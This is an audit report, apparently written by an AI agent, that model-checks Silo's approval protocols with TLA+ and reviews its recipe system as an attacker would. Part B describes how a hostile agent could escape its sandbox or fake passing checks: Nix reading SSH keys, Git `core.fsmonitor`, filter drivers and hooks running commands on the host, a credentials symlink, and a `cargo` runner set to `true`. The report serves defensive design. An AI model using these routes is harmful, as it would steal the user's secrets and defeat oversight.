# Wave 4E counter-checked with TLC, and the recipes part read as an attacker

An agent's work, 2 December 2026, for polarzero. It has two parts.

- **Part A** tries to break the three TLA+ models of
  `research/2026-12-01-rules-precautions-extensions-tla-audit/` (branch
  `research/rules-precautions-tla-audit`, commit `eba2e19d2`, called Wave 4E below) where they were
  not built to look: whether their properties fail a protocol that does nothing, the seam between
  their two rule models, a yes carried by a restore or a fork, two faults in one run, and two
  extensions that wake each other. It adds three models and progress witnesses for all three of
  Wave 4E's models, checked with `tools/tla/tlc`.
- **Part B** reads every entry of `plan/recipes/` for what an attacker can do with it: a hostile
  agent in main, a repository someone else wrote, a poisoned package. It names only what the
  entries' notes have not already weighed.

It builds on Wave 4E and on `research/2026-12-01-plan-and-threat-model-audit/` (branch
`audit/plan-threat-model`, "Track 8"), and repeats neither. It changes no verdict and writes
nothing in `plan/`, `engine/` or `app/`. No `.tla` or `.cfg` file is in the repository: every spec
and configuration is printed in section 9.

Three words recur. A **copy** of a request is a request sent again from the same computer to the
same host, with the same method, path and body (`hold-sentence`). A **late yes** is Wave 4E's term
for your yes when it reaches the helper after the hold ended: the helper keeps it for the next copy.
The **helper** is the process at a computer's boundary that decides each request; the **engine**
keeps your rules, asks and answers.

## 1. Verdict

Wave 4E's 20 rules hold where Wave 4E checked them, and they still hold with two faults in one run.
They do not hold at the places Wave 4E left out.

- **A yes can be spent twice through going back.** Wave 4E's rule 5 says the helper writes that a
  yes is spent before it forwards. It does not say where. If that record sits with the computer, a
  restore puts it back, and one yes forwards the same charge twice with no fault at all. A fork
  that starts from a copy of its parent's helper does the same.
- **A late yes lives too long.** In Wave 4E's own rules model, a late yes is used only by a copy it
  lets through. It waits through copies that a rule denies or allows, and releases a copy days
  later once the rules change. `hold-sentence` says "the next copy".
- **The two rule models do not compose.** Under a precaution, the late yes is never looked at, so
  you are asked again about the copy you said yes to. An opinion from a precaution you removed
  lets a request past the one you set in its place.
- **Two extensions wake each other for ever** under the filter Wave 4E modelled. Rule 9 as Wave 4E
  wrote it stops that, but it also forbids `extensions-in-sequence` and still loops through what a
  precaution writes. A depth carried by every line fixes both.
- **Wave 4E's properties pass a protocol that never lets anything through**, in all three models.
  The rules are right; the evidence needs the progress witnesses added here, and Wave 4E's
  protocols pass them.

In Part B the main point is where a recipe is built. No entry says, and
`claude-code-fetched-by-recipe` says "on the Mac". A recipe's build runs someone else's code: build
scripts, install scripts, a piece's own Nix. On the Mac, outside every boundary, that code runs
with your files and your network. A repository's recipe can be edited by any agent in main, and an
agent's "test my changes" makes Silo build it. The second point is `task-gets-one-commit`: if Silo
reads main's repository with Git on the Mac, Git runs programs that main's own `.git` names.
`nix-store-shared` holds up: each computer keeps its own store on its own disk, so nothing is shared
to poison and a restore brings back the store with the disk.

## 2. Findings

### 2.1 Part A: Wave 4E counter-checked

| # | Severity | What breaks | TLC | Rule to add or change |
|---|---|---|---|---|
| A1 | High | A restore puts back the helper's record of a spent yes. One yes forwards body `h` twice, with no fault: the confirmation had not reached the engine when you restored, so the engine sends the yes again | `SiloHoldForkReplay`, 9 states | The spent list and late yeses are kept outside everything a checkpoint holds |
| A2 | High | A fork whose helper starts from its parent's state carries main's late yes: main and the fork each forward `h` on one yes | `SiloHoldForkReplay`, 8 states | A fork starts with no ask, no late yes and no spent list of its parent |
| A3 | High | A late yes outlives its next copy. You add a deny rule, then say yes: the copy is denied and the yes is kept. The next copy is denied too. You remove the deny, and a copy days later passes on the old yes. Meanwhile the engine resends the yes for as long as the deny stands | `SiloRulePrecautionSeam`, 11 states; Wave 4E's own `SiloRulesAndHolds` for the resends | The next copy uses up a late yes, whatever decides it; a yes a deny refuses at release is spent |
| A4 | Medium-high | Under a precaution, a late yes is never used. The next copy waits for the classifier, is held for you again, and a new ask opens while your yes sits in the helper | `SiloRulePrecautionSeam`, 9 states; no late yes ever releases a copy that waited, 1,053,544 states | A late yes is looked at after the precaution's opinion |
| A5 | Medium | An opinion from a precaution you removed passes the precaution you set after it, which is never asked | `SiloRulePrecautionSeam`, 7 states | An opinion carries the precaution that asked; another precaution in force is asked again |
| A6 | Medium | Two extensions: under the filter Wave 4E modelled, A's tool use wakes B and B's wakes A, for ever. Rule 9 as written stops that, forbids `extensions-in-sequence`, and still loops through the line a precaution writes on A's opinion | `SiloTwoExtCycle`, 19 and 11 states; witness never fires under rule 9 | Every line carries the depth of the wake that caused it; no wake at depth D or more; and a wake budget, since the bound grows threefold per level |
| A7 | Medium | An extension that reads a host may receive its replies before Silo puts placeholders in place of secrets: an OAuth reply's token then reaches someone else's code | Not modelled; plan text | The extension gets the reply the computer got |
| A8 | Medium (evidence) | Each of Wave 4E's three property sets passes a protocol that lets nothing through: no yes forwards, no "let it go on" passes, no tool call takes effect. The dead-action gate does not see it, since the changed action still fires | Three mutants pass every Wave 4E property | Progress witnesses beside each liveness law; Wave 4E's protocols pass them |
| A9 | Low | The record calls an opinion "go" when the helper dropped it because you removed the precaution | `SiloRulePrecautionSeam`, 6 states | The record names the opinion and that it was dropped |
| A10 | Holds | Two faults in one run (helper crash after writing "spent", engine crash, a lost message) | `SiloRulesAndHolds`, 425,268 states, no error | None |

### 2.2 Part B: `plan/recipes/`

| # | Severity | Entry | What an attacker does | Weighed in the notes? |
|---|---|---|---|---|
| B1 | Critical if built on the Mac | `nix-under-recipes`, `claude-code-fetched-by-recipe`, `steps-nix-cannot-describe`, `made-from-a-recipe` | An agent in main adds a piece to the repository's recipe and asks for a test. Its Nix reads `~/.ssh/id_ed25519` while it is evaluated, or its build script runs as you, or a macOS package's install script runs as root on the Mac | No. No entry says where a recipe is built |
| B2 | High | `task-gets-one-commit` | Root in main writes `core.fsmonitor`, a `filter.*.clean` driver, a `post-index-change` script under `.git/hooks`, an LFS URL or a `.git` file pointing at one of your repositories. Silo's "one commit of the working tree" runs them on the Mac | No. Only fetching a recipe's source (`recipe-audit`) and parsing a hostile disk (`file-changes-from-outside`) are weighed |
| B3 | High | `engine-runs-task-checks`, `tasks-test-your-changes` | The check computer is built from the commit's recipe, which the agent wrote, and `cargo test` means what `.cargo/config.toml` in the commit says. A one-line `runner = "true"` passes every test with the tests untouched | Partly: "code written to fake a pass can do it" and "a change to the tests shows" |
| B4 | Medium | `recipe-audit`, `repository-holds-recipes`, `recipe-source-in-repository` | A recipe in a repository you cloned is neither Silo's nor "one you write". Its packages and steps are built on the first "test my changes" with nothing shown | No. Only its rules and secrets wait for your yes |
| B5 | Medium | `nix-store-shared`, `made-from-a-recipe` | Every computer made from one kept disk starts with the same machine identifier, SSH host keys and random seed. `fork-identity` gives new ones to forks only | No |
| B6 | Medium | `recipe-audit` | A poisoned release calls itself a security fix and skips the three-day wait | No: who declares the hole is not said |
| B7 | Medium-low | `computer-use-approvals`, `approvals-set-by-a-recipe` | A recipe's installer runs while System Integrity Protection is off, writes approvals for itself and persists in the kept disk every computer of that recipe starts from | Partly: only a computer handed over with it off |
| B8 | Low | `claude-code-fetched-by-recipe` | A repository's recipe pins an old Claude Code with a known hole; the checksum it names is checked, and nothing else | No |
| B9 | Low | `simulators-for-parallel-agents` | Any agent in main boots, erases or reads another agent's simulator and build folder; simulators share main's pasteboard | Partly: the record names who erased a simulator |
| — | Holds | `nix-store-shared` | No store is shared, so none can be poisoned. The store is on each computer's disk, so a checkpoint and a restore carry it, and a collection inside one computer touches no other | — |

## 3. Part A in detail

### 3.1 What Wave 4E's properties let through

A property set should fail a protocol that does nothing. For each model, one action was replaced by
a broken version through TLC's `<-` override in the configuration, and the model checked again
against all of Wave 4E's own properties, at Wave 4E's bounds or a smaller set where noted.

| Model | The broken protocol | Wave 4E's properties | Progress witness | Real protocol on the witness |
|---|---|---|---|---|
| `SiloPrecautionWait` (1b) | "Let it go on" holds the request for you instead of leaving it to the rules (`MutHRecvPrec`) | All pass, 47,520 states, every action fired | `GoLeadsToRules`: a "go" for a request the rules allow ends it; `GoParksOnlyByRule`. Mutant fails both | Passes, 46,630 states |
| `SiloRulesAndHolds` (1a) | The helper keeps every yes as a late yes and no copy ever spends one (`MutHRecvAns`, `MutGuestSend`) | All pass, 221,268 states (2 requests, versions up to 2, one ask, one fault) | `YesReleasesHeld`: a held copy whose yes is answered and unspent ends. Mutant fails | Passes with one copy, 20,346 states. With two copies it fails, and the trace is finding A3's resend loop |
| `SiloExtensionContainment` (2) | The engine admits calls and refuses each when it carries it out (`MutExecute`) | All pass, 326,909 states (3 changes of grants, 2 calls, 1 outside event) | `ExecProgress`: a call admitted under the grants in force takes effect unless the grants change. Mutant fails | Passes, 6,938 states |

Each model also got a reachability witness: an invariant that says the good thing never happens
(`NoGoForward`, `NoYesForward`, `NoExec`). TLC must break it. It breaks on the real protocols in traces
of 6, 5 and 8 states, and holds on the mutants.

Why Wave 4E's set misses it: its liveness properties end in states a protocol that refuses
everything also reaches. `EveryHoldEnds` and `EveryWaitEnds` count an end at the limit.
`YesNeverLost` counts a yes kept in the helper for good as not lost, so a helper that never spends
one passes. `WakesSettle` holds best for an extension whose calls never run. Wave 4E knew it could
not state "your yes gets the request through" because the limit can fire first (its section 8). The
witnesses above state it with the limit's fairness removed: the limit may still fire, it is
not forced.

The dead-action gate does catch the crudest mutant. With the engine refusing every call at
admission, `Execute` never fires and `tools/tla/tlc` refuses the run. A mutant whose action fires
and does nothing passes the gate.

### 3.2 The seam between the rules model and the precaution model

Wave 4E split its rules model in two because the joint model did not finish. Its own section 8
says: "A late yes that meets a precaution is in neither." `SiloRulePrecautionSeam` puts them back
together at small size: one computer, copies of one request, policy versions that hold both rules
and a precaution, a classifier that may say anything, your answers, late yeses, and one crash of
the helper or the engine. A precaution has an instance number; removing one and setting one again
gives a new number.

Four switches turn the hardened protocol back into Wave 4E's two protocols composed as written.
With all four off, every arrival, wait and answer step is Wave 4E's: a late yes is looked at only
when a copy arrives with no precaution in force and its rules hold it, and an opinion is applied
whenever some precaution is in force.

| Switch | What it adds | Off alone (others on), TLC prints |
|---|---|---|
| `PrecFence` | An opinion is applied only under the precaution instance that asked it. Under another one, that one is asked | `OpinionFromPrecautionInForce`, 7 states |
| `TokenAfterPrecaution` | After the precaution's opinion ("go", "hold" or none), a late yes for this copy releases it where the precaution or the rules would hold it. A deny rule still wins | `NeverAskedAgainAfterYes`, 9 states |
| `NextCopyConsumes` | A late yes can be used only by the next copy, and that copy uses it up whatever decides it. A yes that a deny refuses at release is spent and confirmed | `LateYesNextCopyOnly`, 11 states |
| `HonestLabel` | An opinion of a removed precaution is recorded as dropped | `RecordNamesOpinion`, 6 states |

The traces, with every switch off:

- **A late yes outlives its next copy (A3).** Copy 1 is held by the hold rule and its ask opens. You
  say yes. You add a deny rule, and the helper applies it before your yes arrives. The yes is
  checked again, the deny wins, copy 1 is denied, and the yes is kept as a late yes. Copy 2 comes and
  the deny rule denies it; the yes still waits. You remove the deny rule. Copy 3 is held by the hold
  rule, finds the late yes, and is forwarded. Copy 3 is not the next copy, and nothing bounds how
  late it comes. Wave 4E's own `SiloRulesAndHolds` shows the other half: while the deny stands, the
  engine keeps sending the unconfirmed yes and the helper keeps it, in a cycle TLC printed as the
  counterexample of `YesReleasesHeld` with two copies (12 states and a loop).
- **Asked again after your yes (A4).** A precaution is set. Copy 1 waits for the classifier, which
  says nothing before the limit; the request is held for you, and the hold ends at its limit before
  you answer. You say yes; the yes reaches the helper as a late yes. Copy 2 waits for the
  classifier. Again nothing before the limit, and copy 2 is held for you, with your yes for exactly
  this request sitting in the helper. With every switch off, no copy that waited for a precaution is
  ever forwarded on a late yes, over 1,053,544 states: under a precaution, the late yes of
  `hold-sentence` does nothing.
- **A stale opinion passes a new precaution (A5).** Copy 1 waits for precaution 1, whose classifier
  says "go". You remove the precaution and set a new one (instance 2), and the helper applies that.
  The "go" of instance 1 arrives, the helper sees a precaution in force and applies it: the request
  is forwarded, and precaution 2 never saw it. Wave 4E's precaution model allowed one change of
  policy, so it could not remove a precaution and set one again.
- **The record calls a dropped opinion "go" (A9).** The classifier says "hold"; you remove the
  precaution; the opinion arrives and the rules forward the request; the record's line names the
  precaution's word as "go".

With all four switches on, both first policies (a precaution in force, or a hold rule and no
precaution) pass every property, Wave 4E's and the four new ones, with two copies, policy versions
up to 2, one fault, and liveness and deadlock checking on (1,080,588 and 102,588 states). Three
reachability witnesses break, as they must: a late yes releases a copy that waited for a precaution
(9 states), a "go" from the precaution in force lets a request through (4 states), and a yes
releases a held copy (6 states).

At three copies, the size A3 needs, the hardened protocol was searched for safety without a fault:
no invariant breaks over 57,032,422 states with a hold rule first and versions up to 3, and over
19,324,068 states with a precaution first and versions up to 2. Those two runs are not passes by
this repository's rule: with no fault allowed, the crash actions never fire, and the dead-action
gate refuses them. The same size with one fault was stopped by hand at 42,702,434 states with no
error and its queue still growing. Numbers are in section 5.

Wave 4E's `RecheckAfterWait`, `RecheckAtRelease` and `AnswerFence` alone do not hold the seam. They keep a deny you added from
being passed by a "go" or a yes, which the seam keeps too: with every switch off, Wave 4E's
`DenyAlwaysWins`, `PrecautionGrantsNothing`, `NoFailOpen`, `YesSpentOnce` and `YesSeesItsRules` hold
at the seam, with one fault (1,053,544 states with a precaution first, 102,524 with a hold rule first). What they leave is which yes and which opinion may act
on which copy, and that is what the four switches fix.

### 3.3 A spent yes across restore and fork

Wave 4E's rule 5: "The helper writes that a yes is spent before it forwards the request, and keeps
that list across its own restarts." `what-a-restore-leaves` (answered, not taken) keeps "the
record, what was spent, the rules and precautions, and what you granted or took back" as they are
now; "what was spent" there reads as money. No entry says where the helper's lasting state lives,
or what a fork's helper starts from.

`SiloHoldForkReplay` asks exactly that. main holds a copy of body `h`; you answer yes once. A
checkpoint of main can be taken at any moment, a restore puts main back to it (and its guest sends
`h` again, since its conversation went back too), and a fork of main, now or from the checkpoint,
sends `h` from a second computer. What a restore puts back and a fork copies is main's folder: its
disk and whatever Silo keeps beside it.

| Where the helper keeps its state | What TLC printed |
|---|---|
| Wave 4E as written: the spent list durable and kept with the computer, late yeses in memory | Two forwards in 9 states, no fault. Copy 1 is held; you say yes; a checkpoint is taken; the yes forwards copy 1, writes "spent" and sends its confirmation; you restore to the checkpoint, which puts "spent" back to empty and drops the confirmation the helper had not sent; the guest sends `h` again and it is held; the engine, never told, sends the yes again; the second copy is forwarded |
| Late yeses kept durably too, with the computer | Two forwards in 9 states. Copy 1's hold ends; your yes becomes a late yes; a checkpoint holds it; copy 2 is forwarded on it; a restore puts the late yes back; the guest sends `h` again and it is forwarded |
| The helper's state outside the computer's folder, but a fork's helper starts from a copy of its parent's | Two forwards in 8 states. Your late yes is in main's helper; you fork main; main's next copy is forwarded on it, and so is the fork's |
| Outside everything a checkpoint holds, and a fork starts with nothing of its parent's answers | No error, two faults (a helper crash, a lost confirmation), liveness on: a spent yes is always confirmed. 3,740 states with late yeses durable, 3,940 with them in memory |

The rule to add, beside rule 5: the helper's spent list and late yeses are kept by Silo for that
computer, outside what a checkpoint holds, so no restore puts them back and no fork copies them. A
fork's copies of the same request are a new request from a new computer (`hold-sentence` already
says "from the same computer"), so the fork asks you anew. `budget-of-a-fork` already takes the same
line for money: a fork spends from its parent's budget, it does not get a copy of it.

### 3.4 Two faults in one run

Wave 4E ran one fault per run. `SiloRulesAndHolds` with two faults (two requests, two bodies,
versions up to 2, one ask; any two of a helper crash, an engine crash and a lost message) passes all
nine invariants, the three temporal properties and the action property: 3,719,796 states
generated, 425,268 distinct, depth 18, every action fired. The case the brief named, a helper crash
right after it wrote "spent" followed by an engine crash or a lost confirmation, is inside that run.
`SiloHoldForkReplay` also passes with two faults. A wider two-fault run (two asks, versions up to 3)
was not made.

### 3.5 Two extensions

Wave 4E's rule 9 reads "A line in the record that an extension caused (its tool uses) never wakes an
extension". Its model had one extension and encoded the rule as `c = "own"`: an extension's own tool
use does not wake it. `SiloTwoExtCycle` has two extensions, A and B, both reading main. Each wake
runs a command that may give an opinion. The engine records that tool use as a line
(`extension-tool-use-is-a-fact`). When a precaution you set rests on that extension
(`extension-may-protect`), the precaution acts on main and the helper records that as a line about
main. The guest writes one line.

| How a line wakes an extension | Result |
|---|---|
| Wave 4E's model: only X's own tool use is kept from waking X | `WakesBounded` fails in 19 states. The guest's line wakes A and B; each gives an opinion; A's tool use wakes B and B's wakes A; and so on, each wake a model call billed to your key |
| Rule 9 as written: no tool use of any extension wakes an extension | With a precaution resting on A, it fails in 11 states: A's opinion makes the precaution act on main, the helper's line about main wakes A, and A gives an opinion again. Without a precaution it passes, but `NoSeqWake` holds: B is never woken by A's opinion, which is what `extensions-in-sequence` is |
| Causal depth: each line carries the depth of the wake that caused it, plus one, through tool uses and through what a precaution does; X never wakes on its own tool use; no wake at depth D or more | Passes, safety and liveness: 343 states (D = 2, one guest line), 12,439 (two guest lines), 227,990 (D = 3). B is woken by A's opinion in a trace of 5 states |

The bound is real but grows fast. Each opinion writes two lines (the tool use, the precaution's
act), and they wake three commands. One guest line then causes 2 + 6 + 18 = 26 wakes at depth 3, 13
for each extension. TLC passes with a cap of 13 and fails with 12. So depth bounds the loop, and a
wake budget for each extension, which Track 8 already asked for against lines the guest writes,
is what keeps the bill in hand.

Two cases stay out of reach of any depth. A guest that answers every deny by sending again starts
each round at depth 0; that is Track 8's finding, and its budget covers it. And a line the engine
writes about a computer for its own reasons (a hold limit, a pause) carries no extension's depth.

### 3.6 A secret in a reply an extension reads

`response-to-an-extension` hands an extension that reads a host "the response's status, headers and
body" after it passed. `what-silo-changes-in-traffic` puts a placeholder in a reply in place of a
secret's value or a token made from it. Neither says which reply the extension gets. Case: main
signs in to a service by OAuth; the token endpoint's reply carries `access_token`; the computer gets
a placeholder. An extension granted reading that host gets the body. If it is the reply as the
service sent it, someone else's code holds a live token, and can write it into an opinion's
explanation, which is kept beside the record, shown in an ask and exported with receipts, or send it
to any host its own rules allow. `reading-is-a-grant` states the worst case of a read grant in terms
of the record, and the record never holds a secret's value, so that worst case does not cover this.
`request-content-to-an-extension` already says the request shows "a secret ... as its placeholder";
the reply needs the same sentence. Not modelled: it is a question of which bytes, not of order.

## 4. Part B in detail

### 4.1 Where a recipe is built (B1)

`nix-under-recipes` says Silo builds each recipe with Nix and that "whoever writes a new piece may
use Nix inside it". `claude-code-fetched-by-recipe` says "When Silo builds the recipe on the Mac".
`steps-nix-cannot-describe` has Silo install apps Nix does not package. No entry says that the
build runs inside a computer.

A build runs someone else's code: a derivation's build script, a package's install script, a
piece's Nix. Three concrete ways it reaches your Mac if it runs there:

- **Evaluation reads your files.** Nix evaluated outside pure mode lets an expression read any path
  the user can: `builtins.readFile /Users/you/.ssh/id_ed25519`, placed in a file of the built
  computer. The key then sits in every computer made from that recipe.
- **A build or fetch step runs as you.** On macOS, Nix's isolation of builds (its `sandbox` setting) is off by default. A
  fixed-output fetch reaches any host, outside every rule, and nothing of it is in any record.
- **A macOS package's scripts run on the host.** `installer -pkg X.pkg -target /Volumes/Guest` runs
  the package's `preinstall` and `postinstall` as root on the Mac, not in the guest.

Who can make Silo build a recipe: any agent in main, by editing the repository's recipe
(`repository-holds-recipes` notes "a file that agents in main can edit") and asking for a test
(`tasks-test-your-changes`). Only the rules and secrets the recipe names wait for your yes
(`recipe-source-in-repository`); its packages, pieces and steps do not.

What to put in place: a recipe is built inside a computer made for that build. It holds no secret
and sees nothing of your Mac. Its network reaches only the sources the recipe pins, by hash, and is
recorded like any computer's. Nix is evaluated in pure mode. The disk it leaves is the disk Silo
keeps. Private sources are fetched by the computer made from the recipe, at run time, through its
boundary, so no secret is baked into the kept disk that every computer of the recipe, task computers
included, starts from (`fork-never-more-than-parent` would otherwise be broken by every fresh
computer). This is `extension-ships-a-computer`'s reason at its true size: someone else's code
never runs outside a boundary.

### 4.2 Reading main's repository from outside (B2)

`task-gets-one-commit` reads main's repository from a checkpoint, from outside, and makes "one
commit of the working tree: the last commit plus every change not yet committed, with new files and
without the files the repository ignores". Done with Git on the Mac, that is `git add -A` and
`git write-tree` on a repository whose `.git` root in main wrote. Git then runs what that repository
names:

| Written by main | Runs on the Mac when Silo builds the commit |
|---|---|
| `core.fsmonitor = <command>` in `.git/config` | On `git status` and `git add` |
| `filter.x.clean = <command>` and `* filter=x` in `.gitattributes` | For each file `git add` stages |
| `core.hooksPath` or `.git/hooks/post-index-change` | When the index is written |
| `.lfsconfig` with `lfs.url`, and `credential.helper` | A request from the Mac to a host main chose, and a command to answer its login |
| `.git` as a file holding `gitdir: /Users/you/code/other/.git`, or `objects/info/alternates` | Git reads one of your own repositories into the commit |
| A symbolic link `src/a -> /Users/you/.aws/credentials` | A reader that follows links puts your file in the commit, and the task computers get it |

`recipe-audit`'s notes from Uphill give the rule for fetching a recipe's source, and
`file-changes-from-outside` covers parsing a disk a hostile agent wrote. Neither covers running Git
on what that disk holds. What to put in place: Silo builds the commit with its own reader of the
checkpoint's files and of Git's object format. It runs no program the repository names, reads no
command from `.git/config` or `.gitattributes`, refuses a `.git` file and alternates, stores links
as links, and applies `.gitignore` patterns with its own parser. Where it must call Git, it does so
in a computer, not on the Mac.

### 4.3 What a check proves (B3)

`engine-runs-task-checks` runs each check "in a fresh computer made from the task's recipe and
commit, where no agent ever worked", with "the command of each check ... set outside every
computer". It already says the code under test can fake a pass, and that a change to the tests shows
in the receipt. Two things it does not say:

- **The fresh computer is built from the agent's recipe.** The recipe is in the commit, and the
  agent wrote the commit. A step that puts a `cargo` that prints "test result: ok" earlier on the
  path fakes every pass with no test touched.
- **The command's meaning is in the commit.** `cargo test` reads `.cargo/config.toml`; a line
  `[target.aarch64-unknown-linux-gnu] runner = "true"` makes every test binary "run" as `true`, which
  exits 0. `npm test` runs what `package.json` says; `pytest` reads `conftest.py` and `pytest.ini`.
  None of those is "a change to the tests".

What to put in place: the check computer is made from the recipe Silo stores for the repository,
the one you said yes to, and a commit that changes its recipe is checked only after your yes to the
new one. The receipt names, beside changed tests, every changed file the check's command reads for
its own configuration, as a separate line.

### 4.4 A recipe somebody else wrote (B4)

`recipe-audit` has two cases: Silo audits the recipes it ships, and "a recipe you write is yours to
audit". A third is common: a recipe in a repository you cloned, written by its maintainers, or a
piece shared "as you share any text" (`silo-ships-recipes`). Nothing shows its packages, pieces and
steps before the first build, and an agent's "test my changes" triggers that build.

What to put in place: a recipe source Silo has not built before is shown first, its pieces, packages
and steps and what each runs when it is installed, and built only with your yes, as
`import-then-install` does for an extension. A change to it later is shown as a difference. What it
shows goes through the same cleaning `importing-an-extension`'s notes give for extensions: terminal
control characters, bidirectional overrides and zero-width characters removed. A host name in
`xn--` form is shown as such, so that `registry.npmjs.org` with a Cyrillic letter does not read as
the real one.

### 4.5 Computers made from one kept disk share an identity (B5)

`nix-store-shared` has every computer of a recipe start as a block-sharing copy of the disk Silo
built. That disk holds what its build wrote: `/etc/machine-id`, SSH host keys if the system made
them, the random seed file, and any key a package generated at install. `fork-identity` gives a fork
a new machine identifier and host keys; a computer made from a recipe is "not a copy of another"
(`meanings-for-computers`) and gets nothing. `fork-and-sign-in`'s notes already found that agent
programs treat two computers with one `machine-id` as one machine. What to put in place, as cloud
images do: the kept disk is left with no machine identifier, host keys or seed, and each computer
made from it gets its own at first start, by `fork-identity`'s mechanism.

### 4.6 The security-fix shortcut (B6)

`recipe-audit`: "A fix for a known security hole may skip the wait." The wait exists for a poisoned
release found within days. A poisoned release that announces itself as the fix for a hole is the
same attack with the wait removed. What to put in place: the wait is skipped only when an advisory
published by someone other than the package's publisher (the GitHub Advisory Database or OSV) names
the fixed version, and the update still gets Silo's reading of what it changes.

### 4.7 Approvals written with protection off (B7)

`computer-use-approvals` writes the Accessibility and Screen Recording approvals while System
Integrity Protection is off in the computer, and asks whether it can then be turned back on. The
order is not said. If the recipe's apps and pieces are installed before or during that window, their
install scripts and launch daemons run with protection off: they can write approvals for themselves
in the same database and install what protection would refuse, and all of it stays in the kept disk.
What to put in place: no step of the recipe runs while protection is off; the approvals are written
first, by a start that runs only Silo's step, each bound to the app's code requirement rather than
its path.

### 4.8 Smaller points

- **B8, `claude-code-fetched-by-recipe`.** The version and the checksum both come from the recipe, so
  a repository's recipe can pin an old version with a known hole and pass the check. Silo can check
  against the checksum Anthropic publishes for that version, and refuse a version below a floor it
  keeps for known holes.
- **B9, `simulators-for-parallel-agents`.** All agents in main are one macOS user. Each gets its own
  simulator and build folder by allocation, and any agent can still boot, erase or install into
  another's (`xcrun simctl` lists them all), read its build folder, or read a value another pasted,
  since simulators share main's pasteboard. All of that stays inside main, whose agents
  `main-and-its-agents` treats alike, so it is low. The answer's "no two agents share one" should say
  "Silo gives", which its note on the record already implies.

## 5. Every TLC run

All runs: `tools/tla/tlc` with deadlock checking on and no `--allow-dead-actions`, TLC 2.19
(`tla2tools.jar` 1.7.4), OpenJDK 25, polarzero's M4 Max (16 cores, 64 GB, macOS 26.5), 2 December 2026.
"Pass" means no error and every action fired by name in TLC's coverage report; "actions fired"
counts the actions with at least one transition, as the dead-action gate does. Every run that
printed a trace used one worker, so each invariant's trace is a shortest one; "+ loop" marks a
liveness trace that ends in a cycle. For a run that broke or was stopped, "distinct" and
"generated" are what TLC had reached when it stopped, and the actions fired are counted at that
point. Depth is how deep TLC's breadth-first search went; a liveness check prints none.

**Vacuity and progress, `SiloPrecautionWait` (1b)**

| Run | Purpose | Module, config | Result | Distinct | Generated | Depth | Trace | Actions fired | Time |
|---|---|---|---|---:|---:|---:|---:|---:|---|
| `w4e-1b-final` | Wave 4E's final 1b run, reproduced | `SiloPrecautionWait`, `M1bFinal.cfg` | Pass | 46,630 | 283,141 | 16 |  | 24/24 | 02s |
| `m1b-mutant-w4e-props` | Broken 1b against all of Wave 4E's properties | `W1bProgress`, `W1bVacuity.cfg` | Pass | 47,520 | 288,063 | 16 |  | 24/24 | 23s |
| `m1b-prog-real` | Progress witness, real protocol | `W1bProgress`, `W1bProg-real.cfg` | Pass | 46,630 | 283,141 | 16 |  | 24/24 | 11s |
| `m1b-prog-mut` | Progress witness, broken protocol | `W1bProgress`, `W1bProg-mut.cfg` | `GoParksOnlyByRule` broken | 1,035 | 2,327 | 6 | 6 | 23/24 | 01s |
| `m1b-prog-mut-live` | Progress law alone, broken protocol | `W1bProgress`, `W1bProgLive-mut.cfg` | Liveness broken | 19,456 | 79,304 |  | 10 + loop | 24/24 | 03s |
| `m1b-reach-real` | Reachability witness, real protocol | `W1bProgress`, `W1bReach-real.cfg` | `NoGoForward` broken | 1,035 | 2,327 | 6 | 6 | 23/24 | 00s |
| `m1b-reach-mut` | Reachability witness, broken protocol | `W1bProgress`, `W1bReach-mut.cfg` | Pass | 47,520 | 288,063 | 16 |  | 24/24 | 03s |

**Vacuity, progress and two faults, `SiloRulesAndHolds` (1a)**

| Run | Purpose | Module, config | Result | Distinct | Generated | Depth | Trace | Actions fired | Time |
|---|---|---|---|---:|---:|---:|---:|---:|---|
| `m1a-real-small` | Wave 4E's 1a at these bounds | `W1aProgress`, `W1aReal.cfg` | Pass | 261,780 | 2,050,432 | 18 |  | 21/21 | 01min 03s |
| `m1a-mut-w4e-props` | Broken 1a against all of Wave 4E's properties | `W1aProgress`, `W1aVacuity.cfg` | Pass | 221,268 | 1,782,974 | 17 |  | 21/21 | 32s |
| `m1a-prog-real` | Progress witness, real protocol, two copies | `W1aProgress`, `W1aProg-real.cfg` | Liveness broken | 161,713 | 924,707 |  | 12 + loop | 21/21 | 01min 03s |
| `m1a-prog-mut` | Progress witness, broken protocol, two copies | `W1aProgress`, `W1aProg-mut.cfg` | Liveness broken | 14,031 | 48,596 |  | 12 + loop | 21/21 | 03s |
| `m1a-prog1-real` | Progress witness, real protocol, one copy | `W1aProgress`, `W1aProg1-real.cfg` | Pass | 20,346 | 122,315 | 15 |  | 21/21 | 08s |
| `m1a-prog1-mut` | Progress witness, broken protocol, one copy | `W1aProgress`, `W1aProg1-mut.cfg` | Liveness broken | 9,618 | 43,134 |  | 11 + loop | 21/21 | 04s |
| `m1a-reach-real` | Reachability witness, real protocol | `W1aProgress`, `W1aReach-real.cfg` | `NoYesForward` broken | 544 | 1,158 | 5 | 5 | 19/21 | 00s |
| `m1a-reach-mut` | Reachability witness, broken protocol | `W1aProgress`, `W1aReach-mut.cfg` | Pass | 221,268 | 1,782,974 | 17 |  | 21/21 | 20s |
| `m1a-2fault` | Wave 4E's 1a with two faults | `W1aProgress`, `W1a2Fault.cfg` | Pass | 425,268 | 3,719,796 | 18 |  | 21/21 | 01min 30s |

**Vacuity and progress, `SiloExtensionContainment` (2)**

| Run | Purpose | Module, config | Result | Distinct | Generated | Depth | Trace | Actions fired | Time |
|---|---|---|---|---:|---:|---:|---:|---:|---|
| `m2-real-small` | Wave 4E's model 2 at these bounds | `W2Progress`, `W2Real.cfg` | Pass | 356,262 | 2,068,989 | 16 |  | 14/14 | 21s |
| `m2-mut-w4e-props` | Broken model 2 against all of Wave 4E's properties | `W2Progress`, `W2Vacuity.cfg` | Pass | 326,909 | 1,938,785 | 14 |  | 14/14 | 18s |
| `m2-mutadmit` | Calls refused at admission | `MutAdmit`, `W2MutAdmit.cfg` | No error, but refused by the dead-action gate: `Execute` never fires | 248,879 | 1,525,290 | 13 |  | 13/14 | 01min 27s |
| `m2-prog-real` | Progress witness, real protocol | `W2Progress`, `W2Prog-real.cfg` | Pass | 6,938 | 34,688 | 12 |  | 14/14 | 29s |
| `m2-prog-mut` | Progress witness, broken protocol | `W2Progress`, `W2Prog-mut.cfg` | Liveness broken | 6,684 | 33,741 |  | 12 + loop | 14/14 | 24s |
| `m2-reach-real` | Reachability witness, real protocol | `W2Progress`, `W2Reach-real.cfg` | `NoExec` broken | 32,899 | 110,061 | 8 | 8 | 14/14 | 01s |
